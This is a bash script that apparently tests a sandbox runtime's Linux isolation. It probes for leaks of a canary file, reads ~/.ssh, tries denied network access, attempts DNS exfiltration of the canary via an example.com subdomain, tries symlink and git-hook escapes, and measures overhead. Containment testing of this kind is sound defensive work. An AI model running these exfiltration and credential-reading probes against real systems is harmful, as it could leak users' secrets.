#!/usr/bin/env bash
# Throwaway spike: measure Sandbox Runtime on Linux (bubblewrap) for the Universe ADR.
set -u
B=/tmp/uspike; mkdir -p $B/project $B/outside; cd $B
echo "CANARY-$(openssl rand -hex 8)" > $B/outside/canary.txt; CAN=$(cat $B/outside/canary.txt)
npm init -y >/dev/null; npm i -s @anthropic-ai/sandbox-runtime@0.0.83 >/dev/null 2>&1
S=$B/node_modules/.bin/srt
cat > $B/cfg.json <<J
{"filesystem":{"denyRead":["$B/outside","~/.ssh"],"allowWrite":["$B/project"],"denyWrite":[]},"network":{"allowedDomains":["example.org"],"deniedDomains":[]}}
J
echo "kernel: $(uname -r)"; echo "apparmor_restrict_unprivileged_userns=$(sysctl -n kernel.apparmor_restrict_unprivileged_userns 2>/dev/null || echo n/a)"
echo "bwrap: $(bwrap --version 2>&1)"; echo "socat: $(socat -V 2>&1 | sed -n 2p)"
mkdir -p ~/.ssh && echo "fake known host" > ~/.ssh/known_hosts
run() { cd $B/project; out=$($S --settings $B/cfg.json -c "$2" 2>&1); code=$?; leak=no; echo "$out" | grep -q "$CAN" && leak=YES; echo "| $1 | exit $code | leak $leak | $(echo "$out" | tail -1 | cut -c1-110) |"; }
suite() {
  echo "### $1"
  run "smoke echo" "echo inside-ok"
  run "read canary" "cat $B/outside/canary.txt"
  run "read ~/.ssh" "wc -l ~/.ssh/known_hosts"
  run "write outside" "echo x > $B/outside/w.txt && echo written"; [ -f $B/outside/w.txt ] && echo "  WROTE OUTSIDE" && rm -f $B/outside/w.txt
  run "write inside" "echo x > $B/project/w.txt && echo written"
  run "net denied" "curl -sS -m 8 -o /dev/null -w '%{http_code}' https://example.com"
  run "net allowed" "curl -sS -m 8 -o /dev/null -w '%{http_code}' https://example.org"
  run "direct IP" "curl -sS -m 8 --noproxy '*' -o /dev/null -w '%{http_code}' https://1.1.1.1"
  run "dns exfil" "getent hosts $(echo $CAN | tr A-Z a-z).example.com || echo no-dns"
  run "grandchild node" "node -e \"console.log(require('fs').readFileSync('$B/outside/canary.txt','utf8'))\""
  run "symlink out" "ln -sf $B/outside/canary.txt $B/project/link && cat $B/project/link"
  run "git hook" "git init -q . 2>&1; mkdir -p .git/hooks && echo hi > .git/hooks/pre-commit && echo hook-written"
  run "nested srt" "$S --settings $B/cfg.json -c 'echo nested-ok'"
}
suite "default runner settings"
if ! $S --settings $B/cfg.json -c "echo ok" >/dev/null 2>&1; then
  echo "### applying the bwrap AppArmor profile (Codex docs procedure)"
  sudo apt-get install -y -qq apparmor-profiles apparmor-utils >/dev/null 2>&1
  sudo install -m 0644 /usr/share/apparmor/extra-profiles/bwrap-userns-restrict /etc/apparmor.d/bwrap-userns-restrict && sudo apparmor_parser -r /etc/apparmor.d/bwrap-userns-restrict && echo "profile loaded"
  suite "with bwrap AppArmor profile"
fi
ms() { s=$(date +%s%3N); "$@" >/dev/null 2>&1; e=$(date +%s%3N); echo $((e-s)); }
med() { sort -n | awk '{a[NR]=$1} END{print (a[5]+a[6])/2}'; }
cd $B/project
echo "true unwrapped median ms: $(for i in $(seq 10); do ms /usr/bin/true; done | med)"
echo "true wrapped (srt CLI) median ms: $(for i in $(seq 10); do ms $S --settings $B/cfg.json -- /usr/bin/true; done | med)"
